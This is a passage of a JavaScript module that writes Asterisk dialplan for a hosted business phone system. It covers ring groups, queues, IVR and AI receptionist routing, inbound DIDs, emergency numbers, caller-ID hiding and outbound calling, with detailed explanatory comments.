        L.push(` same => n,NoOp(member ${m} has no handset to ring)`);
        continue;
      }
      // Two reasons to leave somebody out, and they are both read at call
      // time from Asterisk's own database rather than baked in here: this
      // file is written minutes or hours before the call arrives.
      //
      // `hunt/...` is the sign-out somebody did at half past four because
      // they are going home. `wrapup/...` is the moment their last call
      // ended plus the wrap-up time, so the phone is left alone while they
      // finish writing down what the caller said.
      //
      // The wrap-up value is quoted on both sides. An unset key reads as the
      // empty string, and `$[ > 1789006297]` with nothing on the left is a
      // syntax error that logs a warning and evaluates to 0 -- right by
      // accident, and only until somebody reads it. Quoted, an unset key is a
      // string comparison that is cleanly false, and two real numbers still
      // compare numerically.
      const out = `$["\${DB(hunt/${tenant.id}/${g.number}/${m})}"="out"]`;
      // In wrap-up when the rest is in the future *and* no further ahead than a
      // rest can legitimately be (RGWRAPMAX, set above). The upper bound is
      // what makes a clock-glitch entry -- one stamped a year out while the
      // switch's time was wrong -- read as stale rather than as a rest that
      // never ends: past the ceiling the member is rung, and answering rewrites
      // the key with a sane value, so the group heals on the next call.
      const wrap = `\${DB(wrapup/${tenant.id}/${g.number}/${m})}`;
      // Only wrapped in a second $[] when there are two conditions to join.
      // $[$[x]] is legal and evaluates the same, but it is a shape somebody
      // reads twice to be sure of.
      const skip = wrapUp
        ? `$[${out} | $["${wrap}" > "\${EPOCH}" & "${wrap}" <= "\${RGWRAPMAX}"]]`
        : out;
      L.push(
        ` same => n,Set(GRPTARGETS=\${IF(${skip}?\${GRPTARGETS}:\${GRPTARGETS}&${chan})})`,
      );
    }
    L.push(
      // The leading & from the first append, which Dial would read as an
      // empty first target.
      ' same => n,Set(GRPTARGETS=${GRPTARGETS:1})',
      // Everybody signed out is not the same as a group with no members: the
      // caller still has to go somewhere, and it is the same somewhere.
      //
      // With holding on it is no longer necessarily final: everyone may be in
      // wrap-up for another few seconds, which is a wait rather than an
      // absence, so it joins the same holding pattern as a busy group.
      holding
        ? ' same => n,GotoIf($["${GRPTARGETS}" = ""]?hold)'
        : ' same => n,GotoIf($["${GRPTARGETS}" = ""]?nobody)',
    );

    if (bounded) {
      // What is left of the caller's patience, spent on this attempt. Never
      // below 1: Dial reads 0 as "no timeout" and would ring forever at the
      // exact moment the group was supposed to give up.
      L.push(
        ' same => n,Set(RGLEFT=$[${RGEND} - ${EPOCH}])',
        ` same => n,GotoIf($[\${RGLEFT} < 1]?giveup)`,
        ...declineAware(tenant, g.number),
        ' same => n,Dial(${GRPTARGETS},${RGLEFT},${RGOPTS})',
      );
    } else {
      // No second argument at all. Dial with no timeout rings until somebody
      // answers or the caller hangs up, which is the whole point of the
      // switch -- a call that must not be allowed to reach a mailbox.
      L.push(...declineAware(tenant, g.number), ' same => n,Dial(${GRPTARGETS},,${RGOPTS})');
    }

    // Everything from here runs only when nobody answered. An answered call
    // ends inside Dial -- see the handler push above -- so there is no
    // "answered" branch to write here, and one that was here before was a
    // branch nothing ever took.
    //
    // Wrap-up is set in the hangup handler for the same reason: this was the
    // place it was written, and it therefore rested a member only on the
    // calls they had not taken.
    if (holding) {
      L.push(
        // Busy or unreachable is the case this whole loop exists for. Anything
        // else -- nobody picked up in time -- is not something waiting will
        // fix, so it goes to the fallback.
        ' same => n,GotoIf($["${DIALSTATUS}" = "BUSY" | "${DIALSTATUS}" = "CHANUNAVAIL"]?hold)',
        ` same => n,Set(RGOUTCOME_${g.id}=unanswered)`,
        ` same => n,Goto(fallback-${g.id},s,1)`,
        '',
        /*
         * The holding pattern, and the cap on it.
         *
         * GROUP_COUNT is asked *before* this caller joins, so the comparison
         * is against the number already waiting and `max_waiting` is the
         * number of people on hold rather than that number minus one.
         *
         * The group is set only for the wait and cleared the moment it ends,
         * which is what makes the setting mean what its label says. Left set,
         * it would keep counting the caller through the ringing and the whole
         * conversation, and "most callers waiting: 3" would start turning
         * people away while nobody was waiting at all -- three members simply
         * being on calls.
         */
        ` same => n(hold),GotoIf($[\${GROUP_COUNT(rg${g.id}@ringgroup)} >= ${maxWaiting}]?full)`,
        ` same => n,Set(GROUP(ringgroup)=rg${g.id})`,
      );
      if (bounded) {
        L.push(
          ' same => n,Set(RGLEFT=$[${RGEND} - ${EPOCH}])',
          ' same => n,GotoIf($[${RGLEFT} < 1]?giveup)',
          // Never hold past the deadline -- otherwise the caller waits out a
          // full interval after the group has already given up on them.
          ` same => n,Set(RGWAIT=\${IF($[\${RGLEFT} < ${RETRY}]?\${RGLEFT}:${RETRY})})`,
          ' same => n,MusicOnHold(,${RGWAIT})',
        );
      } else {
        L.push(` same => n,MusicOnHold(,${RETRY})`);
      }
      L.push(
        ' same => n,Set(GROUP(ringgroup)=)',
        ' same => n,Goto(try)',
        '',
        // Turned away at the door rather than held. The fallback is where a
        // caller this group cannot take goes, and a full group is exactly
        // that -- a mailbox they can leave a message in beats a busy tone.
        // Through the fallback's busy entrance, so the mailbox plays the
        // greeting recorded for "everybody is busy" rather than the one for
        // "nobody picked up".
        ` same => n(full),NoOp(${sanitize(g.name)} already has ${maxWaiting} caller(s) waiting)`,
        ` same => n,Set(RGOUTCOME_${g.id}=full)`,
        ` same => n,Goto(fallback-${g.id},busy,1)`,
        '',
      );
    } else {
      L.push(
        // Not held, so busy is final -- but it is still a different sentence
        // from "nobody picked up", and the mailbox has a greeting for each.
        ' same => n,GotoIf($["${DIALSTATUS}" = "BUSY" | "${DIALSTATUS}" = "CHANUNAVAIL"]?allbusy)',
        ` same => n,Set(RGOUTCOME_${g.id}=unanswered)`,
        ` same => n,Goto(fallback-${g.id},s,1)`,
        ` same => n(allbusy),Set(RGOUTCOME_${g.id}=busy)`,
        ` same => n,Goto(fallback-${g.id},busy,1)`,
        '',
      );
    }

    if (bounded) {
      L.push(
        ` same => n(giveup),NoOp(${sanitize(g.name)} rang for ${g.ring_time}s without an answer)`,
        ` same => n,Set(RGOUTCOME_${g.id}=unanswered)`,
        ` same => n,Goto(fallback-${g.id},s,1)`,
        '',
      );
    }

    // Only where something still jumps to it. With holding on, an empty
    // target list is a wait rather than an absence, so nothing reaches this
    // and emitting it would leave a label in the file that never runs --
    // which is the kind of thing somebody later reads as the path a caller
    // took.
    if (!holding) {
      L.push(
        ` same => n(nobody),NoOp(everybody in ${sanitize(g.name)} is signed out)`,
        ` same => n,Set(RGOUTCOME_${g.id}=nobody)`,
        ` same => n,Goto(fallback-${g.id},s,1)`,
        '',
      );
    }

    // A member declined (see renderDeclined): the group's fallback, at once,
    // and the other members stop ringing. Reached only by that redirect --
    // every block above ends in a Goto -- and not a hold-and-retry even with
    // holding on, because a refusal is an answer, not a busy line.
    L.push(
      ` same => n(declined),NoOp(a member of ${sanitize(g.name)} declined the call)`,
      ` same => n,Set(RGOUTCOME_${g.id}=declined)`,
      ' same => n,Set(GROUP(ringgroup)=)',
      ` same => n,Goto(fallback-${g.id},s,1)`,
      '',
    );

    // Signing in and out, per person.
    //
    // Two forms of the same code. `*47<group>` toggles whoever dialled it,
    // which is what somebody types on a keypad; `*47<group>*<extension>` does
    // one named person, which is what a *key* uses -- because a lamp needs a
    // hint, a hint is a static line in this file, and "the caller's own
    // membership" cannot be a hint. So the key on Dana's phone dials and
    // watches her own form of the code.
    L.push(
      `exten => ${FEATURE_CODES.hunt_toggle}${g.number},1,NoOp(sign in/out of ${sanitize(g.name)})`,
      ` same => n,Goto(${FEATURE_CODES.hunt_toggle}${g.number}*\${CALLERID(num)},1)`,
      '',
    );
    for (const m of memberNumbers) {
      const code = `${FEATURE_CODES.hunt_toggle}${g.number}*${m}`;
      const state = `Custom:hunt-${tenant.id}-${g.number}-${m}`;
      L.push(
        `exten => ${code},1,NoOp(${m} signing in or out of ${sanitize(g.name)})`,
        ' same => n,Answer()',
        ` same => n,GotoIf($["\${DB(hunt/${tenant.id}/${g.number}/${m})}" = "out"]?in)`,
        ` same => n,Set(DB(hunt/${tenant.id}/${g.number}/${m})=out)`,
        // The lamp. Custom device state is the only kind a dialplan can set,
        // and the hint below is what turns it into something a phone can
        // subscribe to -- without it the key toggles correctly and never
        // lights, which reads as the feature not working.
        ` same => n,Set(DEVICE_STATE(${state})=NOT_INUSE)`,
        ' same => n,Playback(agent-loggedoff)',
        ' same => n,Hangup()',
        ` same => n(in),Set(DB(hunt/${tenant.id}/${g.number}/${m})=in)`,
        ` same => n,Set(DEVICE_STATE(${state})=INUSE)`,
        ' same => n,Playback(agent-loginok)',
        ' same => n,Hangup()',
        `exten => ${code},hint,${state}`,
        '',
      );
    }
  }

  // Signing in and out of a queue, and the night switch.
  L.push(...renderQueueSignIn(tenant, queues));
  // The break key, and the extensions the portal's agent buttons dial; and
  // supervisor monitoring where the account has switched it on. See
  // services/queue-dialplan.js. Both are nothing at all for an account
  // without queue agents or without monitoring.
  const agentPlan = renderQueueAgents(tenant, queues);
  const supervisorPlan = renderSupervisor(tenant);
  L.push(...agentPlan.tenantLines, ...supervisorPlan.tenantLines);
  // *72 / *73 / *78 / *79, on an account that has switched them on.
  L.push(...renderStarCodes(tenant));
  L.push(...renderNightSwitch(tenant));
  // The hot-desk sign-in and sign-out codes; nothing at all for an account
  // with hot desking off or no hot desk phones. See services/hotdesk.js.
  L.push(...renderHotDesk(tenant));

  // Only the three that add extensions to *this* context. The rest open a
  // `[context]` of their own and have moved to the bottom of this function --
  // see the note there, which is about a fault this ordering caused.
  L.push(...renderPickup(tenant));
  L.push(...renderPaging(tenant));
  // Nothing at all for an account with no conference rooms.
  L.push(...renderConferences(tenant));
  L.push(...renderParking(tenant));
  // In the tenant's own context, with the extensions it describes. See
  // renderHints: this is what makes a BLF key on a desk phone light up.
  L.push(...renderHints(tenant));

  for (const q of queues) {
    if (q.status !== 'active') {
      // A disabled queue still has to answer the number, or the caller hears
      // nothing at all. Straight to the overflow is the honest outcome.
      L.push(
        `exten => ${q.number},1,NoOp(Queue ${sanitize(q.name)} is disabled)`,
        countHop(tenant),
        ' same => n,Answer()',
        ...queueOverflow(tenant, q),
        '',
      );
      continue;
    }

    // t/T let either party transfer; the queue's own options come from the
    // ast_queues realtime view, not from here -- one place for them, and it
    // is the one app_queue actually reads.
    const options = ['t', 'T'];
    // `x` lets the *called* party -- the agent -- start a recording part-way
    // through the call. It is the one-touch key and nothing else: automatic
    // recording of a queue comes from monitor_type in the ast_queues view,
    // and using this option for it would give a queue that records nothing
    // until an agent presses something.
    //
    // Offered only when the queue is not already being recorded, for the same
    // reason as on an extension: automixmon toggles, and an agent who can
    // start a recording on a recorded call can also stop one.
    const queueTouch = !q.record_calls && recordingSettings.on_demand === 'on';
    if (queueTouch) options.push('x');
    L.push(
      `exten => ${q.number},1,NoOp(Queue ${sanitize(q.name)})`,
      countHop(tenant),
      ' same => n,Answer()',
      ' same => n,Set(__CALL_DIRECTION=inbound)',
      ' same => n,Set(CDR(direction)=inbound)',
      // Which queue the call came through, so an agent's phone and the CDR
      // both say so rather than showing a bare caller id.
      // The class the switch knows it by: an upload's is t<account>-<name>,
      // never the moh:<name> the portal stores. Anything else as it always was.
      ` same => n,Set(CHANNEL(musicclass)=${String(q.music_class ?? '').startsWith('moh:') || /^t\d+-/.test(String(q.music_class ?? '')) ? mohClassFor(tenant.id, q.music_class) : sanitize(q.music_class || 'default')})`,
      ` same => n,Set(__QUEUE_NAME=${sanitize(q.name)})`,
      // Wake the agents who are apps. No wait here, unlike everywhere else:
      // app_queue keeps looking at its members for as long as somebody is
      // waiting, so an app that registers two seconds from now is rung two
      // seconds from now -- and holding the caller outside the queue would
      // only delay the place in it they are waiting for.
      ...(wakingApps() && appsAmong(appOnLine, queueMembers(q.id)).length
        ? [wakeMobile(tenant)]
        : []),
      ...queueRecording(tenant, q, recordingSettings, queueTouch),
      ...pauseKeyOn(recordingSettings),
      // The announcement the caller hears once, on joining. Played here
      // rather than handed to app_queue, whose `announce` is read to the
      // agent; a name that no longer resolves to a file is left out.
      ...(promptPathFor(tenant.id, q.join_announce) ? [` same => n,Playback(${promptPathFor(tenant.id, q.join_announce)})`] : []),
      // max_wait 0 means wait indefinitely; app_queue reads an empty timeout
      // that way, and passing a literal 0 would drop the caller at once.
      legsFor(),
      ` same => n,Queue(${tenant.slug}-${q.number},${options.join('')}${pauseCode(recordingSettings) ? `b(recpre-${tenant.id}^s^1)` : REDIRECT_WATCH(tenant.id)},,,${q.max_wait > 0 ? q.max_wait : ''})`,
      // Reached when the queue gives up: timed out, full, or nobody able to
      // take it. Without this the caller is hung up on without a word.
      ` same => n,NoOp(Queue ${sanitize(q.name)} did not answer -- QUEUESTATUS=\${QUEUESTATUS})`,
      // And the queue report hears why. A caller turned away at the door --
      // full, or nobody logged in -- never joined, so app_queue raises
      // nothing else about them. See services/queue-events.js.
      ` same => n,UserEvent(QueueResult,QTenant: ${tenant.id},QQueue: ${q.id},QId: \${UNIQUEID},` +
        'QStatus: ${QUEUESTATUS},QNum: ${FILTER(0-9+,${CALLERID(num)})})',
      ...queueOverflow(tenant, q),
      '',
    );
  }

  // The IVR's own number lives here; the menu itself is a context of its own,
  // built below.
  for (const ivr of ivrs) {
    L.push(
      `exten => ${ivr.number},1,NoOp(IVR ${sanitize(ivr.name)})`,
      // Reaching a menu is a hop. Pressing a key inside one is not -- a
      // caller going round a menu because they cannot decide is not looping,
      // and cutting them off for it would look exactly like this working.
      countHop(tenant),
      ' same => n,Answer()',
      // A moment before the greeting: the first syllable is otherwise clipped
      // on a call that has only just been answered.
      ' same => n,Wait(1)',
      ` same => n,Goto(ivr-${ivr.id},s,1)`,
      '',
    );
  }

  // Same arrangement for a receptionist: the number here, the conversation in
  // a context of its own. The Goto is what puts the caller in that context
  // before the agent is dialled, which is what confines the agent's transfers
  // to the options on it.
  for (const bot of bots) {
    L.push(
      `exten => ${bot.number},1,NoOp(AI receptionist ${sanitize(bot.name)})`,
      countHop(tenant),
      ` same => n,Goto(ai-${bot.id},s,1)`,
      '',
    );
  }

  let emergencyBack = [];
  if (dids.length) {
    L.push(`; ---- inbound DID routing (from [from-pstn])`);
    const ringsBack = emergencyBackNumbers(tenant);
    emergencyBack = renderEmergencyBack(tenant, ringsBack, exts);
    const tests = testCallSettings();
    for (const d of dids) {
      L.push(
        `exten => ${d.e164},1,NoOp(Inbound ${sanitize(d.label || d.e164)})`,
        ...comesBack(d, tests),
        ` same => n,Set(CHANNEL(language)=en)`,
        // Stamped here as well as in from-pstn. Belt and braces on purpose:
        // some deployments point a trunk straight at the tenant context and
        // never traverse from-pstn at all, and a call that arrives by any
        // other route still has to be billable to somebody. Setting it twice
        // costs nothing; not being able to say whose call it was costs the
        // call.
        ` same => n,Set(CHANNEL(accountcode)=tenant-${tenant.id})`,
        // Inherited by the channel (__) so the extension this lands on can
        // tell a call off the street from one desk phone ringing another.
        ' same => n,Set(__CALL_DIRECTION=inbound)',
        // The same fact where the CDR can carry it: CALL_DIRECTION is a
        // channel variable, and channel variables do not reach cdr_manager.
        // Only CDR variables do, via its [mappings] section.
        ' same => n,Set(CDR(direction)=inbound)',
        // What the caller actually dialled. Asterisk's own CDR destination is
        // the *last* extension the channel reached, so an inbound call that
        // ends in a menu is recorded as having been made to "s" -- which is
        // what the call history showed. The number they rang is the useful
        // answer and the only one anybody recognises.
        ` same => n,Set(CDR(did)=${d.e164})`,
        // What the audio was like on the carrier's leg. A handler rather than
        // a trailing line, because this call can end in a menu, a mailbox or
        // a transfer and only a handler runs on all of them.
        ` same => n,Set(CHANNEL(hangup_handler_push)=qos-${tenant.id},s,1)`,
        // Somebody ringing back about an emergency call, on an account with a
        // phone kept for those (renderEmergencyBack). Nothing at all on any
        // other, nor on a number no such phone is rung back on.
        ...(ringsBack.has(d.e164) ? [` same => n,Gosub(${EMERGENCY_BACK_CONTEXT(tenant.id)},${d.e164},1)`] : []),
        // Blocked callers first, before anything else looks at the call.
        // A blocked caller must not reach the night greeting either -- that
        // is still an answer, and answering tells a dialler the number is
        // live.
        ...(hasBlocks(tenant) ? [` same => n,Gosub(screen-${tenant.id},s,1)`] : []),
        // Then whether it looks like spam. After blocking, because a caller
        // the account named explicitly does not need a verdict -- and before
        // the clock, because a rejected call should not reach the night
        // greeting any more than a blocked one should.
        ...(spamActive(tenant) ? [` same => n,Gosub(spam-${tenant.id},s,1)`] : []),
        // Is the office open? Asked before the number's own destination,
        // because after hours the answer replaces it rather than following
        // it. Only emitted when closed hours actually route somewhere -- see
        // nightRoutingActive.
        ...hoursCheck(tenant, d),
        d.destination_type === 'unrouted'
          ? ' same => n,Playback(ss-noservice)'
          : d.destination_type === 'fax'
            ? didFax(tenant, d.destination_id, d.e164)
            : d.destination_type === 'voicemail'
            ? // Straight to a mailbox: an out-of-hours line, or a number
              // taking messages with no handset behind it. destination_id is
              // the mailbox row, not an extension number.
              didVoicemail(tenant, d.destination_id, d.e164)
            : didGoto(tenant, d),
        ' same => n,Hangup()',
        '',
      );
    }
  }

  // ---- outbound
  //
  // Recording an outbound call needs somewhere to hang the MixMonitor, and
  // the tenant context is the only place that knows whose extension is
  // dialling. Explicit extensions above always beat these patterns, so 911,
  // 933, 988, 711 and every internal number keep their own handling.
  //
  // Deliberately specific patterns rather than _X. -- a catch-all would
  // swallow mistyped extensions and send them to the carrier.
  const outboundPatterns = ['_NXXNXXXXXX', '_1NXXNXXXXXX', '_011.', '_+.'];

  // The other three-digit service numbers. 211, 311, 511 and 811 are free
  // community and utility lines and none of the patterns above matches a
  // three-digit number, so they were answered 404 like 988 was. They leave
  // the way any outside call does -- recorded if the line records, presenting
  // its caller id, counted against the ceiling -- and are named one by one
  // rather than as a pattern. _N11 would also be 411, 611 and 911, and a
  // pattern cannot step aside for the one number a parking lot holds:
  // res_parking refuses a lot any of whose numbers a pattern matches.
  //
  // Unlike 911, 988 and 711 these give way to what the account already has.
  // Nobody's safety turns on 311, and a desk that has been extension 311 for
  // years must go on ringing after an update. What the context answers is
  // read back from the lines written so far rather than from the tables, so a
  // kind of thing added to this function tomorrow is covered without being
  // remembered here; a parking lot's numbers are not in these lines at all
  // (res_parking registers them) and are asked for separately.
  const answered = new Set();
  for (const line of L.join('\n').split('\n')) {
    const exten = /^exten => ([^,]+),1,/.exec(line);
    if (exten) answered.add(exten[1]);
  }
  const lotNumbers = parkedNumbers(tenant.id);
  const unclaimed = (s) => !answered.has(s.number) && !lotNumbers.has(s.number);
  const passedThrough = SERVICE_NUMBERS.filter((s) => s.handling === 'through');
  const notOffered = SERVICE_NUMBERS.filter((s) => s.handling === 'refused');

  // +911 and +1911, from a phone or program set to put a + or a +1 in front of
  // whatever it is given, and the same of 933, 988 and 711: the number itself,
  // through its own entry. The outside pattern for a + used to take them, and a
  // 911 call went to the carrier like any other, with no address and nobody on
  // site told -- or, on an account on hold, was refused.
  //
  // Not 1911 without the plus, which was here once and rang 911 for people who
  // meant something else: four digits are the start of extension 19115 on a
  // phone that sends them one at a time, one key too many after 191, and an
  // extension somebody still dials the week after it was deleted. A plus is
  // in nobody's extension.
  for (const number of NEVER_CHECKED.filter((n) => answered.has(n))) {
    L.push(`exten => +${number},1,Goto(${number},1)`, `exten => +1${number},1,Goto(${number},1)`);
  }
  L.push('');

  L.push('; ---- outbound');
  for (const s of [...passedThrough, ...notOffered].filter((s) => !unclaimed(s))) {
    L.push(`; ${s.number} is left to what this account already has on that number.`);
  }
  // Calling restricted for non-payment (services/collections.js): the outside
  // patterns answer with a short recording and refuse, and nothing else in
  // this context changes. 911, 933, 988 and 711 are explicit extensions
  // written above, which Asterisk matches before any pattern, so they connect
  // exactly as they always do; so do the free community lines (211, 311,
  // 511, 811), which cost nothing and include the "call before you dig" and
  // crisis-referral numbers. Calls coming in, and voicemail, are not in
  // these patterns at all. Only for an account that is restricted: every
  // other account's context is written exactly as it was.
  const restricted = Boolean(tenant.calling_restricted);
  if (restricted) {
    for (const pattern of outboundPatterns) {
      L.push(
        `exten => ${pattern},1,NoOp(Outbound \${EXTEN} from \${CHANNEL(endpoint)} refused: calling is restricted on this account)`,
        ' same => n,Set(CDR(direction)=outbound)',
        ` same => n,Verbose(1,Skyway: tenant-${tenant.id} (${sanitize(tenant.name)}) has calling restricted -- outbound \${EXTEN} refused)`,
        // Early media rather than an answer: the caller hears the words, and
        // the call is not recorded as answered -- nothing was connected and
        // nothing should be rated or billed as if it had been.
        ' same => n,Progress()',
        ` same => n,Playback(${restrictedPrompt()},noanswer)`,
        // 21, "call rejected": a refusal by policy. Not congestion, which
        // invites a redial that will get the same answer.
        ' same => n,Hangup(21)',
        '',
      );
    }
  }
  // `hidden` is the same call with *67 in front of the number: every line of the
  // ordinary one, so that it is recorded, limited and refused as that is, and
  // three more that keep the number from being shown (renderHiddenNumber).
  const callOut = (pattern, hidden = false) => {
    const number = hidden ? '${EXTEN:3}' : '${EXTEN}';
    L.push(
      `exten => ${hidden ? withHideCode(pattern) : pattern},1,NoOp(Outbound ${number} from \${CHANNEL(endpoint)}${hidden ? ', number not shown' : ''})`,
      ...strayFromTrunk(tenant),
      ' same => n,Set(__CALL_DIRECTION=outbound)',
      // The same fact, recorded where the CDR can carry it. CALL_DIRECTION is
      // a channel variable and channel variables do not reach cdr_manager --
      // only CDR variables do, via the [mappings] section of
      // cdr_manager.conf. Without this the portal guessed direction from how
      // many digits were dialled, so an inbound call to extension 1001 was
      // filed as an internal one.
      ' same => n,Set(CDR(direction)=outbound)',
      // The line placing the call, captured before anything rewrites the
      // caller id. Everything below keys off this rather than off
      // CALLERID(num), which is about to stop being the extension number.
      ' same => n,Set(CALLER_LINE=${CALLERID(num)})',
      // Which line is dialling, so the recording policy is that extension's
      // and the row lands against the right person.
      ` same => n,Gosub(rec-${tenant.id},\${CALLER_LINE},1(outbound))`,
      ...startRecording(recordingSettings),
      ...pauseKeyOn(recordingSettings),
      // Caller id last, after the recording gosub has had the extension
      // number it needs. Ordering is load-bearing: presenting the DID first
      // would send rec-<tenant> looking up an extension called +12125550100,
      // and the call would silently stop being recorded.
      ` same => n,Gosub(cid-${tenant.id},\${CALLER_LINE},1)`,
      ...(hidden ? hideNumber(tenant) : []),
      ` same => n,Goto(outbound,${number},1)`,
      '',
    );
  };
  const calledOut = [...(restricted ? [] : outboundPatterns), ...passedThrough.filter(unclaimed).map((s) => s.number)];
  for (const pattern of calledOut) callOut(pattern);

  // *67 and a number: the call, without showing whose it is. Not one of the
  // four that must never fail to arrive, nor ever arrive without saying where
  // from: with *67 in front they are the number itself, through its own entry,
  // and nothing about them is hidden. An exact number is matched before any
  // pattern, so none of the ones below can take them.
  for (const number of NEVER_CHECKED.filter((n) => answered.has(n))) {
    for (const form of [number, `+${number}`, `+1${number}`, ...(number === '911' ? ['9911'] : [])]) {
      L.push(`exten => ${withHideCode(form)},1,Goto(${number},1)`);
      // Twice is what comes of a phone that puts it in front by itself, under
      // somebody who dials it as well: refused, for these four, it was nobody.
      L.push(`exten => ${withHideCode(withHideCode(form))},1,Goto(${number},1)`);
    }
  }
  L.push('');
  for (const pattern of calledOut) callOut(pattern, true);
  // On hold for an unpaid bill: refused as the number is without it.
  if (restricted) for (const pattern of outboundPatterns) L.push(`exten => ${withHideCode(pattern)},1,Goto(\${EXTEN:3},1)`, '');

  // 411 and 611 are answered here and go nowhere. 411 is directory assistance,
  // which the carrier charges for by the call, and 611 is a telephone
  // company's own repair line, which this platform is not. Left out they were
  // a 404 and whatever the handset makes of one; the same recording an
  // unrouted number plays says the number is not in service and to check it.
  // The company directory is a different thing on a different code -- *411,
  // which starts with a star and is untouched by any of this.
  for (const s of notOffered.filter(unclaimed)) {
    L.push(
      `exten => ${s.number},1,NoOp(${s.number} is not offered -- the company directory is ${FEATURE_CODES.directory})`,
      ' same => n,Playback(ss-noservice)',
      ' same => n,Hangup()',
      '',
    );
  }

  /*
   * Everything with a `[context]` of its own, and all of it *after* the
   * tenant's own extensions.
   *
   * -------------------------------------------------------------------------
   * Why the order is load-bearing
   *
   * This is a flat list of lines, so a `[context]` header emitted halfway
   * through captures every `exten =>` after it. Seven of these renderers used
   * to be called from the middle of the function, and the last of them opened
   * `[hours-N]` -- so the inbound DID routing and every outbound pattern, both
   * pushed after it, were written into the office-hours context instead of the
   * tenant's.
   *
   * The result was a switch that looked entirely correct. The file was
   * generated, current, owned right, included and loaded; `dialplan show`
   * listed the patterns; the sync reported no changes; the doctor passed. And
   * every outbound call was refused with 404 Not Found, because the context
   * the endpoint actually dials from had no outbound patterns in it -- while
   * internal extensions, feature codes and 911, which come earlier in the
   * file, all worked perfectly.
   *
   * Inbound was broken by the same line: from-pstn does
   * `Goto(tenant-N,<did>,1)` and the DID had been written into `[hours-N]`.
   *
   * Nothing about that is visible from either end. So: contexts last, and
   * dialplan-contexts.test.js checks that every extension is where it belongs
   * rather than trusting the reading of this file.
   * -------------------------------------------------------------------------
   */
  L.push(...renderMobileWake(tenant, { lines: appOnLine, groups, queues, queueMembers }));
  if (callable) L.push(...renderTestPhones(tenant, testLines));
  // Always, not only when the account has a paging group: an overhead paging
  // adapter is an extension rather than a group, and both Gosub here. A Gosub
  // into a context that does not exist is a runtime error on a live page,
  // which is the worst moment to discover it.
  L.push(...renderPageHeaders(tenant));
  L.push(...renderHopGuard(tenant));
  L.push(...renderScreening(tenant));
  L.push(...renderSpam(tenant));
  L.push(...renderQos(tenant));
  L.push(...renderHours(tenant));
  L.push(...renderAfterHours(tenant));
  // Named schedules (services/schedules.js): nothing at all for an account
  // that has none.
  for (const schedule of schedulesOf(tenant.id)) {
    if (!scheduleRoutingActive(tenant, schedule)) continue;
    L.push(...renderScheduleHours(tenant, schedule));
    L.push(...renderScheduleAfterHours(tenant, schedule));
  }
  L.push(...renderIvrs(tenant, ivrs, exts));
  L.push(...renderRingGroupContexts(tenant, groups));
  L.push(...renderAiReceptionists(tenant, bots));
  L.push(...renderEmergencyLocations(tenant));
  L.push(...renderEmergencyOutbound(tenant));
  L.push(...renderEmergencyAlert(tenant, appOnLine));
  // Nothing at all on an account with no phone kept for emergency calls.
  L.push(...renderEmergencyOnly(tenant, answered), ...emergencyBack);
  L.push(...renderCallerId(tenant));
  L.push(...renderHiddenNumber(tenant));
  L.push(...renderStray(tenant));
  L.push(...renderRecording(tenant));
  L.push(...renderVoicemail(tenant));
  L.push(...renderParkTimeout(tenant));
  L.push(...agentPlan.contexts, ...supervisorPlan.contexts);
  L.push(...renderForwardOut(tenant, exts));
  L.push(...renderHotDeskList(tenant));
  return L.join('\n') + '\n';
}

// ---------------------------------------------------------------- factory ---

/**
 * Which switch this process talks to.
 *
 * Exported so the preflight banner and the factory answer the question the
 * same way. They did not: the banner compared the raw value to 'ami' while
 * the factory lower-cased it first, so ASTERISK_DRIVER=AMI printed "this is a
 * simulated switch. No real call will be placed" and then connected to the
 * real one. Being told the opposite of what is happening is worse than being
 * told nothing.
 */
export function driverKind(env = process.env) {
  return String(env.ASTERISK_DRIVER || 'mock').trim().toLowerCase();
}

let driver;
export function asterisk() {
  if (!driver) {
    const kind = driverKind();
    if (kind === 'ami') {
      driver = new AmiDriver({
        host: process.env.AMI_HOST || '127.0.0.1',
        port: Number(process.env.AMI_PORT || 5038),
        username: process.env.AMI_USER || 'portal',
        password: process.env.AMI_PASSWORD || '',
      });
    } else {
      driver = new MockDriver();
      console.log('[asterisk] using simulated driver (set ASTERISK_DRIVER=ami for a real PBX)');
    }
  }
  return driver;
}

/**
 * Whether the link to the switch is up right now: true, false, or null when
 * this process has not opened one.
 *
 * For /api/health, which the watchdog reads every five minutes. It asks
 * without making the driver the way asterisk() would: a node of a cluster
 * that is not the one talking to the switch has none, and being asked how
 * things are must not be what connects it.
 */
export function switchLink() {
  return driver ? Boolean(driver.connected) : null;
}

// ------------------------------------------------- the generators, guarded --
//
// Every file the switch is configured from is generated through one of
// these, and while one runs nothing read from the database can carry a line
// break or a dialplan expression: lib/config-safe.js. The functions above
// are the unguarded bodies and are not exported, so there is no way to
// generate a file around the guard.
export const renderPjsipConf = whileGenerating(renderPjsipConfUnguarded);
export const renderParkingConf = whileGenerating(renderParkingConfUnguarded);
export const renderTrunks = whileGenerating(renderTrunksUnguarded);
export const renderVoicemailConf = whileGenerating(renderVoicemailConfUnguarded);
export const renderFeatures = whileGenerating(renderFeaturesUnguarded);
export const renderOutbound = whileGenerating(renderOutboundUnguarded);
export const renderFromPstn = whileGenerating(renderFromPstnUnguarded);
export const renderDialplan = whileGenerating(renderDialplanUnguarded);
